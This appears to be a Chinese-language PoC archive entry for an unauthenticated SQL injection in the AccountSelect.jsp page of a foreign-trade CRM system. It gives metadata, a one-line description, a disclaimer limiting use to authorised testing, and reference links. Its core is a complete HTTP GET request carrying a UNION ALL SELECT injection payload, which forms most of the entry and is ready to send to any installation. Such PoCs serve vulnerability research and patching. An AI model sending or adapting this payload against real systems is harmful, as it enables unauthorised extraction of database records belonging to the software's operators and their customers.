---
title: 维达外贸客户关系管理系统 AccountSelect 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 维达外贸客户关系管理系统AccountSelect
published: '2025-10-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10296.html
biupoc_url: https://poc.biu.life/ti/QGLJGa9f-lR2qEmB6WHGCr_grvFHoNAEe9CSTtleGHCws9Jv4YLXEzicC1BkodB62HAnzCXOhxBs2FngZJZwtVI1N9yPE9IEpgLvBggNoRCmIT09Ik1m-wal3HuWXs_1OcgX
references:
- https://ddpoc.com/DVB-2025-10296.html
- https://cn-sec.com/archives/4656935.html
- https://www.wlaqsys.com/archives/12647
- https://cn-sec.com/archives/4019236.html
- https://bdziyi.com/66197/
- https://www.wlaqsys.com/archives/12654
---

# 维达外贸客户关系管理系统 AccountSelect 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QGLJGa9f-lR2qEmB6WHGCr_grvFHoNAEe9CSTtleGHCws9Jv4YLXEzicC1BkodB62HAnzCXOhxBs2FngZJZwtVI1N9yPE9IEpgLvBggNoRCmIT09Ik1m-wal3HuWXs_1OcgX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：维达外贸客户关系管理系统AccountSelect
- **收录日期**：2025-10-28
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统 AccountSelect 存在SQL注入漏洞，未经身份验证得攻击者可以通过该漏洞获取数据库敏感信息。

## PoC

```http
GET /wap/common/AccountSelect.jsp?ids=1%29+UNION+ALL+SELECT+NULL%2CNULL%2CCHAR%28126%29%2Bsys.fn_sqlvarbasetostr(HashBytes('MD5','1'))%2BCHAR%28126%29%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL--+x&returnType=11 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.652.107 Safari/537.36
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统-accountselect-存在sql注入漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统-accountselect-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10296.html
- https://ddpoc.com/DVB-2025-10296.html
- https://cn-sec.com/archives/4656935.html
- https://www.wlaqsys.com/archives/12647
- https://cn-sec.com/archives/4019236.html
- https://bdziyi.com/66197/
- https://www.wlaqsys.com/archives/12654
